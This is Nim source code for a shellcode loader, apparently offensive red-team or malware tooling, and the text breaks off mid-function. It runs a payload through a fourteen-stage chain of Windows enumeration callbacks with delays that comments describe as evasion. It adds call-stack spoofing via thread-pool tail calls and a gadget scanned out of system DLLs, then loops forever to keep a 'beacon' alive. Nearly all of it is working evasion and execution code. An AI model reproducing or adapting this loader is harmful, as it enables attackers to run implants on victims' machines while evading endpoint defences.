  pCertEnumSystemStore = cast[CertEnumSystemStoreType](
    GetProcAddress(hCrypt32, "CertEnumSystemStore"))
  pCertEnumSystemStoreLocation = cast[CertEnumSystemStoreLocationType](
    GetProcAddress(hCrypt32, "CertEnumSystemStoreLocation"))
  pCryptEnumOIDInfo = cast[CryptEnumOIDInfoType](
    GetProcAddress(hCrypt32, "CryptEnumOIDInfo"))

  # User32 APIs
  pEnumChildWindows = cast[EnumChildWindowsType](
    GetProcAddress(hUser32, "EnumChildWindows"))
  pEnumDesktopsW = cast[EnumDesktopsWType](
    GetProcAddress(hUser32, "EnumDesktopsW"))
  pGetProcessWindowStation = cast[GetProcessWindowStationType](
    GetProcAddress(hUser32, "GetProcessWindowStation"))
  pEnumDesktopWindows = cast[EnumDesktopWindowsType](
    GetProcAddress(hUser32, "EnumDesktopWindows"))
  pEnumDisplayMonitors = cast[EnumDisplayMonitorsType](
    GetProcAddress(hUser32, "EnumDisplayMonitors"))
  pGetDC = cast[GetDCType](GetProcAddress(hUser32, "GetDC"))
  pReleaseDC = cast[ReleaseDCType](GetProcAddress(hUser32, "ReleaseDC"))

  # GDI32 APIs
  pEnumFontFamiliesExW = cast[EnumFontFamiliesExWType](
    GetProcAddress(hGdi32, "EnumFontFamiliesExW"))
  pEnumFontsW = cast[EnumFontsWType](
    GetProcAddress(hGdi32, "EnumFontsW"))
  pEnumObjects = cast[EnumObjectsType](
    GetProcAddress(hGdi32, "EnumObjects"))

  # Kernel32 APIs
  pEnumLanguageGroupLocalesW = cast[EnumLanguageGroupLocalesWType](
    GetProcAddress(hKernel32, "EnumLanguageGroupLocalesW"))
  pEnumResourceTypesExW = cast[EnumResourceTypesExWType](
    GetProcAddress(hKernel32, "EnumResourceTypesExW"))

  # DbgHelp API
  pEnumerateLoadedModules64 = cast[EnumerateLoadedModules64Type](
    GetProcAddress(hDbgHelp, "EnumerateLoadedModules64"))

  # PowrProf API
  pEnumPwrSchemes = cast[EnumPwrSchemesType](
    GetProcAddress(hPowrProf, "EnumPwrSchemes"))

  callbackApisResolved = true

  when defined(VERBOSE):
    echo "[+] Callback Chain APIs resolved"

# Execute-once gate template using load and store
template executeOnceGate(ctx: ptr ChainContext, gateIndex: int32): bool =
  let current = load(ctx.gateFlags[gateIndex], moSequentiallyConsistent)
  if current == 0:
    store(ctx.gateFlags[gateIndex], 1, moSequentiallyConsistent)
    true
  else:
    false

# Forward declaration
proc dispatchCallbackRoutines(ctx: ptr ChainContext)

#
# Individual Callback Handlers (14 callbacks)
#

# Callback 1: CertEnumSystemStore
proc certEnumSystemStoreHandler(
  pvSystemStore: pointer,
  dwFlags: DWORD,
  pStoreInfo: pointer,
  pvReserved: pointer,
  pvArg: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](pvArg)
  if not executeOnceGate(ctx, 0):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 1/14: CertEnumSystemStore"

  # Sleep between callbacks for temporal evasion
  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 2: CertEnumSystemStoreLocation
proc certEnumStoreLocationHandler(
  pwszStoreLocation: LPCWSTR,
  dwFlags: DWORD,
  pvReserved: pointer,
  pvArg: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](pvArg)
  if not executeOnceGate(ctx, 1):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 2/14: CertEnumSystemStoreLocation"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 3: CryptEnumOIDInfo
proc cryptEnumOIDInfoHandler(
  pInfo: pointer,
  pvArg: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](pvArg)
  if not executeOnceGate(ctx, 2):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 3/14: CryptEnumOIDInfo"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 4: EnumChildWindows
proc enumChildWindowsHandler(
  hwnd: HWND,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 3):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 4/14: EnumChildWindows"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 5: EnumDesktopsW
proc enumDesktopsHandler(
  lpszDesktop: LPWSTR,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 4):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 5/14: EnumDesktopsW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 6: EnumDesktopWindows
proc enumDesktopWindowsHandler(
  hwnd: HWND,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 5):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 6/14: EnumDesktopWindows"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 7: EnumDisplayMonitors
proc enumDisplayMonitorsHandler(
  hMonitor: HMONITOR,
  hdcMonitor: HDC,
  lprcMonitor: ptr RECT,
  dwData: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](dwData)
  if not executeOnceGate(ctx, 6):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 7/14: EnumDisplayMonitors"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 8: EnumerateLoadedModules64
proc enumerateLoadedModulesHandler(
  ModuleName: PCSTR,
  ModuleBase: DWORD64,
  ModuleSize: ULONG,
  UserContext: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](UserContext)
  if not executeOnceGate(ctx, 7):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 8/14: EnumerateLoadedModules64"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 9: EnumFontFamiliesExW
proc enumFontFamiliesExHandler(
  lpelfe: pointer,
  lpntme: pointer,
  FontType: DWORD,
  lParam: LPARAM
): int32 {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 8):
    return 1

  when defined(VERBOSE):
    echo "[*] Callback Chain 9/14: EnumFontFamiliesExW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return 1

# Callback 10: EnumFontsW
proc enumFontsHandler(
  lpelfe: pointer,
  lpntme: pointer,
  FontType: DWORD,
  lParam: LPARAM
): int32 {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 9):
    return 1

  when defined(VERBOSE):
    echo "[*] Callback Chain 10/14: EnumFontsW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return 1

# Callback 11: EnumLanguageGroupLocalesW
proc enumLangGroupLocalesHandler(
  LanguageGroup: DWORD,
  Locale: DWORD,
  lpLocaleString: LPWSTR,
  lParam: LONG_PTR
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 10):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 11/14: EnumLanguageGroupLocalesW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 12: EnumObjects
proc enumObjectsHandler(
  lpLogObject: pointer,
  lParam: LPARAM
): int32 {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 11):
    return 1

  when defined(VERBOSE):
    echo "[*] Callback Chain 12/14: EnumObjects"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return 1

# Callback 13: EnumPwrSchemes
proc enumPwrSchemesHandler(
  uiIndex: UINT,
  dwName: DWORD,
  sName: LPWSTR,
  dwDesc: DWORD,
  sDesc: LPWSTR,
  pp: pointer,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 12):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 13/14: EnumPwrSchemes"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 14 (FINAL): EnumResourceTypesExW - Executes Payload
proc finalPayloadCallback(
  hModule: HMODULE,
  lpType: LPWSTR,
  lParam: LONG_PTR
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 13):
    return TRUE

  when defined(VERBOSE):
    echo "[+] Callback Chain 14/14: EnumResourceTypesExW - EXECUTING PAYLOAD"
    echo &"[*] Payload address: {cast[uint](ctx.payloadAddr):X}"
    echo &"[*] Payload size: {ctx.payloadSize} bytes"

  # Cast payload address to function and execute
  let shellcodeProc = cast[proc() {.stdcall.}](ctx.payloadAddr)
  shellcodeProc()

  return TRUE

#
# Dispatcher: Triggers next callback in chain
#
proc dispatchCallbackRoutines(ctx: ptr ChainContext) =
  case ctx.nextGate
  of 0:
    # Callback 1: CertEnumSystemStore
    const CERT_SYSTEM_STORE_CURRENT_USER = 0x00010000
    if pCertEnumSystemStore != nil:
      discard pCertEnumSystemStore(
        CERT_SYSTEM_STORE_CURRENT_USER,
        nil,
        cast[pointer](ctx),
        cast[CertEnumSystemStoreProc](certEnumSystemStoreHandler)
      )

  of 1:
    # Callback 2: CertEnumSystemStoreLocation
    if pCertEnumSystemStoreLocation != nil:
      discard pCertEnumSystemStoreLocation(
        0,
        cast[pointer](ctx),
        cast[CertEnumSystemStoreLocationProc](certEnumStoreLocationHandler)
      )

  of 2:
    # Callback 3: CryptEnumOIDInfo
    if pCryptEnumOIDInfo != nil:
      discard pCryptEnumOIDInfo(
        0,  # All groups
        0,  # No flags
        cast[pointer](ctx),
        cast[CryptEnumOIDInfoProc](cryptEnumOIDInfoHandler)
      )

  of 3:
    # Callback 4: EnumChildWindows
    if pEnumChildWindows != nil:
      discard pEnumChildWindows(
        cast[HWND](0),  # NULL = desktop window
        cast[ChildEnumProc](enumChildWindowsHandler),
        cast[LPARAM](ctx)
      )

  of 4:
    # Callback 5: EnumDesktopsW
    if pGetProcessWindowStation != nil and pEnumDesktopsW != nil:
      let hwinsta = pGetProcessWindowStation()
      if hwinsta != 0:
        discard pEnumDesktopsW(
          hwinsta,
          cast[DesktopEnumProc](enumDesktopsHandler),
          cast[LPARAM](ctx)
        )

  of 5:
    # Callback 6: EnumDesktopWindows
    if pEnumDesktopWindows != nil:
      discard pEnumDesktopWindows(
        cast[HDESK](0),  # NULL = current desktop
        cast[WindowEnumProc](enumDesktopWindowsHandler),
        cast[LPARAM](ctx)
      )

  of 6:
    # Callback 7: EnumDisplayMonitors
    if pEnumDisplayMonitors != nil:
      discard pEnumDisplayMonitors(
        cast[HDC](0),  # NULL
        nil,
        cast[MONITORENUMPROC](enumDisplayMonitorsHandler),
        cast[LPARAM](ctx)
      )

  of 7:
    # Callback 8: EnumerateLoadedModules64
    if pEnumerateLoadedModules64 != nil:
      discard pEnumerateLoadedModules64(
        cast[HANDLE](-1),  # Current process
        cast[EnumLoadedModulesCallback](enumerateLoadedModulesHandler),
        cast[pointer](ctx)
      )

  of 8:
    # Callback 9: EnumFontFamiliesExW
    if pGetDC != nil and pEnumFontFamiliesExW != nil and pReleaseDC != nil:
      let hdc = pGetDC(cast[HWND](0))
      if hdc != 0:
        var logfont: LOGFONTW
        logfont.lfCharSet = DEFAULT_CHARSET
        discard pEnumFontFamiliesExW(
          hdc,
          addr logfont,
          cast[FONTENUMPROCW](enumFontFamiliesExHandler),
          cast[LPARAM](ctx),
          0
        )
        discard pReleaseDC(cast[HWND](0), hdc)

  of 9:
    # Callback 10: EnumFontsW
    if pGetDC != nil and pEnumFontsW != nil and pReleaseDC != nil:
      let hdc = pGetDC(cast[HWND](0))
      if hdc != 0:
        discard pEnumFontsW(
          hdc,
          nil,  # All fonts
          cast[FontEnumProc](enumFontsHandler),
          cast[LPARAM](ctx)
        )
        discard pReleaseDC(cast[HWND](0), hdc)

  of 10:
    # Callback 11: EnumLanguageGroupLocalesW
    if pEnumLanguageGroupLocalesW != nil:
      const LGRPID_ARABIC = 0x0001
      discard pEnumLanguageGroupLocalesW(
        cast[LangGroupLocaleEnumProc](enumLangGroupLocalesHandler),
        LGRPID_ARABIC,
        0,  # No flags
        cast[LONG_PTR](ctx)
      )

  of 11:
    # Callback 12: EnumObjects
    if pGetDC != nil and pEnumObjects != nil and pReleaseDC != nil:
      let hdc = pGetDC(cast[HWND](0))
      if hdc != 0:
        const OBJ_BRUSH = 2
        discard pEnumObjects(
          hdc,
          OBJ_BRUSH,
          cast[GdiEnumProc](enumObjectsHandler),
          cast[LPARAM](ctx)
        )
        discard pReleaseDC(cast[HWND](0), hdc)

  of 12:
    # Callback 13: EnumPwrSchemes
    if pEnumPwrSchemes != nil:
      discard pEnumPwrSchemes(
        cast[PwrSchemesEnumProc](enumPwrSchemesHandler),
        cast[LPARAM](ctx)
      )

  of 13:
    # Callback 14 (FINAL): EnumResourceTypesExW
    if pEnumResourceTypesExW != nil:
      const RESOURCE_ENUM_VALIDATE = 0x0008
      discard pEnumResourceTypesExW(
        cast[HMODULE](0),  # NULL = current module
        cast[EnumResTypeProc](finalPayloadCallback),
        cast[LONG_PTR](ctx),
        RESOURCE_ENUM_VALIDATE,
        0  # Default language
      )

  else:
    when defined(VERBOSE):
      echo "[!] Callback chain completed (unexpected state)"

#
# Main Entry Point: Execute via Callback Chain
#
proc executeViaCallbackChain*(shellcodeAddr: pointer, shellcodeSize: int): bool {.exportc, dynlib.} =
  ## Main entry point for 14-level callback chain execution
  ## No thread creation - pure callback-driven execution
  ##
  ## Args:
  ##   shellcodeAddr: Pointer to shellcode (or Caro-Kann stub)
  ##   shellcodeSize: Size of shellcode/stub in bytes
  ##
  ## Returns:
  ##   true if chain started successfully

  when defined(VERBOSE):
    echo "[*] ===== CALLBACK CHAIN EXECUTION ====="
    echo "[*] Initializing 14-level deep callback chain"
    echo &"[*] Payload address: {cast[uint](shellcodeAddr):X}"
    echo &"[*] Payload size: {shellcodeSize} bytes"
    echo "[*] No CreateThread - pure callback-driven execution"
    echo ""

  # Initialize callback chain APIs (resolve function pointers)
  initCallbackChainApis()

  # Initialize chain context
  var ctx = ChainContext(
    nextGate: 0,
    payloadAddr: shellcodeAddr,
    payloadSize: shellcodeSize
  )

  # Zero out all gate flags (atomic initialization)
  for i in 0..<32:
    store(ctx.gateFlags[i], 0'i32, moSequentiallyConsistent)

  when defined(VERBOSE):
    echo "[*] Starting callback chain..."
    echo ""

  # Start the callback chain (callback 1)
  dispatchCallbackRoutines(addr ctx)

  return true


#═══════════════════════════════════════════════════════════════
# CALLSTACK SPOOFING - FFI to Original Assembly
#═══════════════════════════════════════════════════════════════
# Links against the original compiled Callback.asm from ThreadPoolExecChain
# This guarantees the x64 assembly works correctly
#═══════════════════════════════════════════════════════════════

when USE_TAIL_CALL_CHAIN:
  import winim/lean
  when defined(VERBOSE):
    import strformat

  # Link against the compiled assembly library
  {.passL: "C:\\Users\\admin\\Desktop\\home\\claude_loader\\libraries\\libcallback.lib".}

  # External symbols from Callback.asm
  var GCONTEXT* {.importc: "GCONTEXT".}: pointer
  var GINDEX* {.importc: "GINDEX".}: uint64
  var GCCTX* {.importc: "GCCTX".}: pointer
  var GLOCK* {.importc: "GLOCK".}: uint64

  # External callbacks from Callback.asm (raw procedure symbols)
  proc FirstCallback_impl {.importc: "FirstCallback".}
  proc GenericCallback_impl {.importc: "GenericCallback".}
  proc LastCallback_impl {.importc: "LastCallback".}

  # Helper procs to get callback addresses
  proc FirstCallback*(): pointer {.inline.} =
    cast[pointer](FirstCallback_impl)

  proc GenericCallback*(): pointer {.inline.} =
    cast[pointer](GenericCallback_impl)

  proc LastCallback*(): pointer {.inline.} =
    cast[pointer](LastCallback_impl)

  # WorkItemContext structure (56 bytes, must match C++ definition)
  type
    PWorkItemContext* = ptr WorkItemContext
    WorkItemContext* {.packed.} = object
      fun*: pointer           # 8 bytes - Function pointer
      retAddress*: pointer    # 8 bytes - Return address
      argc*: uint64           # 8 bytes - Argument count (0-4)
      args*: array[4, pointer] # 32 bytes - Arguments

  const WORK_ITEM_SIZE* = 56  # sizeof(WorkItemContext)

  # MODULEINFO structure for K32GetModuleInformation
  type
    MODULEINFO* {.pure.} = object
      lpBaseOfDll*: pointer
      SizeOfImage*: DWORD
      EntryPoint*: pointer

  # Windows API for module information
  proc K32GetModuleInformation*(hProcess: HANDLE, hModule: HMODULE,
                                lpmodinfo: ptr MODULEINFO, cb: DWORD): WINBOOL
                                {.stdcall, dynlib: "kernel32", importc: "K32GetModuleInformation".}

  #═══════════════════════════════════════════════════════════════
  # PATTERN SEARCH - Gadget Discovery
  #═══════════════════════════════════════════════════════════════

  proc findGadgetMultiDll*(): pointer =
    ## Searches multiple DLLs for the MOV [RBX], RAX gadget pattern
    ## Returns gadget address or nil if not found

    # Gadget pattern: MOV [RBX], RAX
    # E8 ?? ?? ?? ?? 48 89 03 B8 01 00 00 00 EB 06 48 89 02 48 89 03 48 83 C4 20 5B C3
    let pattern = [0xE8'u8, 0x00, 0x00, 0x00, 0x00, 0x48, 0x89, 0x03, 0xB8, 0x01, 0x00, 0x00, 0x00, 0xEB, 0x06, 0x48, 0x89, 0x02, 0x48, 0x89, 0x03, 0x48, 0x83, 0xC4, 0x20, 0x5B, 0xC3]
    let mask = "x????xxxxxxxxxxxxxxxxxxxxxx"  # x = match, ? = wildcard

    let dlls = ["wininet.dll", "kernel32.dll", "ntdll.dll", "user32.dll", "advapi32.dll", "ws2_32.dll"]

    for dllName in dlls:
      when defined(VERBOSE):
        echo &"    [*] Checking {dllName}..."

      let hModule = GetModuleHandleA(dllName)
      if hModule == 0:
        continue

      # Get module info
      var modInfo: MODULEINFO
      if K32GetModuleInformation(GetCurrentProcess(), hModule, addr modInfo, cast[DWORD](sizeof(MODULEINFO))) == 0:
        continue

      let baseAddr = cast[ptr UncheckedArray[byte]](modInfo.lpBaseOfDll)
      let moduleSize = modInfo.SizeOfImage

      # Scan for pattern
      var i = 0
      while i < cast[int](moduleSize) - pattern.len:
        var found = true
        for j in 0..<pattern.len:
          if mask[j] == 'x' and baseAddr[i + j] != pattern[j]:
            found = false
            break

        if found:
          let gadgetAddr = cast[pointer](cast[uint64](baseAddr) + cast[uint64](i) + 5)  # +5 offset after CALL
          when defined(VERBOSE):
            echo &"        [+] Gadget found at 0x{cast[int](gadgetAddr):X}"
          return gadgetAddr

        i += 1

    when defined(VERBOSE):
      echo "    [!] Gadget not found in any DLL"
    return nil

  #═══════════════════════════════════════════════════════════════
  # WORK ITEM MANAGEMENT
  #═══════════════════════════════════════════════════════════════

  proc allocWorkItems*(count: int): PWorkItemContext =
    ## Allocates memory for work items
    let size = count * WORK_ITEM_SIZE
    let mem = VirtualAlloc(nil, cast[SIZE_T](size), MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
    if mem == nil:
      return nil

    # Zero out memory
    zeroMem(mem, size)

    when defined(VERBOSE):
      echo &"[*] Allocated {count} work items ({size} bytes) at 0x{cast[int](mem):X}"

    return cast[PWorkItemContext](mem)

  proc freeWorkItems*(workItems: PWorkItemContext) =
    ## Frees work items memory
    if workItems != nil:
      discard VirtualFree(workItems, 0, MEM_RELEASE)

  #═══════════════════════════════════════════════════════════════
  # CHAIN EXECUTION
  #═══════════════════════════════════════════════════════════════

  proc executeChain*(workItems: PWorkItemContext, chainDepth: int,
                     firstCallback: PTP_WORK_CALLBACK): bool =
    ## Executes a tail-call chain via thread pool using original assembly
    ## Returns true on success, false on failure

    # Initialize global context (these are the external symbols from ASM)
    GCONTEXT = workItems
    GINDEX = 0
    GLOCK = 0

    when defined(VERBOSE):
      echo &"[*] Initialized globals: GCONTEXT=0x{cast[int](GCONTEXT):X}, GINDEX={GINDEX}, GLOCK={GLOCK}"

    # Create thread pool work
    let work = CreateThreadpoolWork(firstCallback, workItems, nil)
    if work == nil:
      when defined(VERBOSE):
        echo &"[!] CreateThreadpoolWork failed: {GetLastError()}"
      return false

    when defined(VERBOSE):
      echo &"[*] Submitting thread pool work..."

    # Submit work
    SubmitThreadpoolWork(work)

    when defined(VERBOSE):
      echo "[*] Chain submitted - shellcode executing in worker thread"
      echo "[*] Waiting 5 seconds for execution..."

    Sleep(5000)  # Give it time to execute

    when defined(VERBOSE):
      echo "[+] Execution complete"
      echo "[*] Entering infinite loop to keep beacon alive..."

    # Keep process alive for beacons
    while true:
      Sleep(10000)

    return true


#═══════════════════════════════════════════════════════════════
# TAIL-CALL CHAIN EXECUTION
#═══════════════════════════════════════════════════════════════
# Executes shellcode via REAL tail-call chains using thread pool
# Based on ThreadPoolExecChain by @d_ept
#
# Chain: ThreadPool → FirstCallback → WinAPI1 → GenericCallback → WinAPI2 → LastCallback → Shellcode
# Uses jmp (tail call) to create artificial call stacks through LEGITIMATE Windows APIs
#═══════════════════════════════════════════════════════════════

when USE_TAIL_CALL_CHAIN:
  import winim/lean
  import random
  when defined(VERBOSE):
    import strformat

  # Note: FFI bindings to original ThreadPoolExecChain assembly (libcallback.lib)
  # are already included from evasion/callstack_spoof_ffi.nim

  #═══════════════════════════════════════════════════════════════
  # CHAIN BUILDING - Multiple Windows API hops
  #═══════════════════════════════════════════════════════════════

  type
    ChainType = enum
      Chain0,  # K32EnumPageFilesW → EnumFontFamiliesW → Shellcode
      Chain1,  # InitOnceExecuteOnce → EnumUILanguagesW → Shellcode
      Chain2   # EnumChildWindows → EnumDisplayMonitors → Shellcode

  # Global storage for shellcode pointer (needed for double-dereference in LastCallback)
  var g_shellcodePtr: pointer

  # Global storage for Chain1 (InitOnceExecuteOnce) - must persist after function returns
  var g_initOnce: INIT_ONCE
  var g_lpContext: pointer

  proc buildChain0*(shellcodeAddr: pointer, gadgetAddr: pointer, workItems: PWorkItemContext): int =
    ## Chain 0: K32EnumPageFilesW → EnumFontFamiliesW → Shellcode
    ## 3 work items (2 enum APIs + shellcode)

    let hKernel32 = LoadLibraryA("kernel32.dll")
    let hGdi32 = LoadLibraryA("gdi32.dll")

    if hKernel32 == 0 or hGdi32 == 0:
      return 0

    let pK32EnumPageFilesW = GetProcAddress(hKernel32, "K32EnumPageFilesW")
    let pEnumFontFamiliesW = GetProcAddress(hGdi32, "EnumFontFamiliesW")

    if pK32EnumPageFilesW == nil or pEnumFontFamiliesW == nil:
      return 0

    # WorkItem 0: K32EnumPageFilesW (calls GenericCallback as callback)
    var item0 = cast[PWorkItemContext](cast[uint64](workItems))
    item0.fun = cast[pointer](pK32EnumPageFilesW)
    item0.retAddress = nil
    item0.argc = 2
    item0.args[0] = GenericCallback()  # Callback
    item0.args[1] = nil  # pContext = NULL

    # WorkItem 1: EnumFontFamiliesW (calls LastCallback as callback)
    let hDC = GetDC(cast[HWND](0))
    var item1 = cast[PWorkItemContext](cast[uint64](workItems) + 56)
    item1.fun = cast[pointer](pEnumFontFamiliesW)
    item1.retAddress = nil
    item1.argc = 4
    item1.args[0] = cast[pointer](hDC)  # hdc
    item1.args[1] = nil  # lpLogfont = NULL (all fonts)
    item1.args[2] = LastCallback()  # Callback = LastCallback
    item1.args[3] = nil  # lParam = NULL

    # WorkItem 2: Shellcode (executed by LastCallback with gadget)
    # CRITICAL: LastCallback does double-dereference! Store addr of pointer to shellcode
    g_shellcodePtr = shellcodeAddr  # Store shellcode address
    var item2 = cast[PWorkItemContext](cast[uint64](workItems) + 112)
    item2.fun = addr g_shellcodePtr  # Pass ADDRESS of pointer (for double deref!)
    item2.retAddress = gadgetAddr
    item2.argc = 0

    return 3  # 3 items in chain

  proc buildChain1*(shellcodeAddr: pointer, gadgetAddr: pointer, workItems: PWorkItemContext): int =
    ## Chain 1: InitOnceExecuteOnce → EnumUILanguagesW → Shellcode
    ## 3 work items (2 enum APIs + shellcode)

    let hKernel32 = LoadLibraryA("kernel32.dll")

    if hKernel32 == 0:
      return 0

    let pInitOnceExecuteOnce = GetProcAddress(hKernel32, "InitOnceExecuteOnce")
    let pEnumUILanguagesW = GetProcAddress(hKernel32, "EnumUILanguagesW")

    if pInitOnceExecuteOnce == nil or pEnumUILanguagesW == nil:
      return 0

    # WorkItem 0: InitOnceExecuteOnce (calls GenericCallback as callback)
    # Use global variables so they persist after function returns!
    g_initOnce.Ptr = nil
    g_lpContext = nil

    var item0 = cast[PWorkItemContext](cast[uint64](workItems))
    item0.fun = cast[pointer](pInitOnceExecuteOnce)
    item0.retAddress = nil
    item0.argc = 4
    item0.args[0] = addr g_initOnce  # InitOnce (global!)
    item0.args[1] = GenericCallback()  # Callback
    item0.args[2] = nil  # Parameter = NULL
    item0.args[3] = addr g_lpContext  # Context (global!)

    # WorkItem 1: EnumUILanguagesW (calls LastCallback as callback)
    var item1 = cast[PWorkItemContext](cast[uint64](workItems) + 56)
    item1.fun = cast[pointer](pEnumUILanguagesW)
    item1.retAddress = nil
    item1.argc = 3
    item1.args[0] = LastCallback()  # Callback = LastCallback
    item1.args[1] = cast[pointer](0x08'u64)  # dwFlags = MUI_LANGUAGE_ID
    item1.args[2] = nil  # lParam = NULL

    # WorkItem 2: Shellcode (executed by LastCallback with gadget)
    # CRITICAL: LastCallback does double-dereference! Store addr of pointer to shellcode
    g_shellcodePtr = shellcodeAddr  # Store shellcode address
    var item2 = cast[PWorkItemContext](cast[uint64](workItems) + 112)
    item2.fun = addr g_shellcodePtr  # Pass ADDRESS of pointer (for double deref!)
    item2.retAddress = gadgetAddr
    item2.argc = 0

    return 3  # 3 items in chain

  proc buildChain2*(shellcodeAddr: pointer, gadgetAddr: pointer, workItems: PWorkItemContext): int =
    ## Chain 2: EnumChildWindows → EnumDisplayMonitors → Shellcode
    ## 3 work items (2 enum APIs + shellcode)

    let hUser32 = LoadLibraryA("user32.dll")

    if hUser32 == 0:
      return 0

    let pEnumChildWindows = GetProcAddress(hUser32, "EnumChildWindows")
    let pEnumDisplayMonitors = GetProcAddress(hUser32, "EnumDisplayMonitors")

    if pEnumChildWindows == nil or pEnumDisplayMonitors == nil:
      return 0

    # WorkItem 0: EnumChildWindows (calls GenericCallback as callback)
    var item0 = cast[PWorkItemContext](cast[uint64](workItems))
    item0.fun = cast[pointer](pEnumChildWindows)
    item0.retAddress = nil
    item0.argc = 3
    item0.args[0] = cast[pointer](0'u64)  # hwndParent = NULL (desktop)
    item0.args[1] = GenericCallback()  # Callback
    item0.args[2] = nil  # lParam = NULL

    # WorkItem 1: EnumDisplayMonitors (calls LastCallback as callback)
    var item1 = cast[PWorkItemContext](cast[uint64](workItems) + 56)
    item1.fun = cast[pointer](pEnumDisplayMonitors)
    item1.retAddress = nil
    item1.argc = 4
    item1.args[0] = nil  # hdc = NULL
    item1.args[1] = nil  # lprcClip = NULL
    item1.args[2] = LastCallback()  # Callback = LastCallback
    item1.args[3] = nil  # dwData = NULL

    # WorkItem 2: Shellcode (executed by LastCallback with gadget)
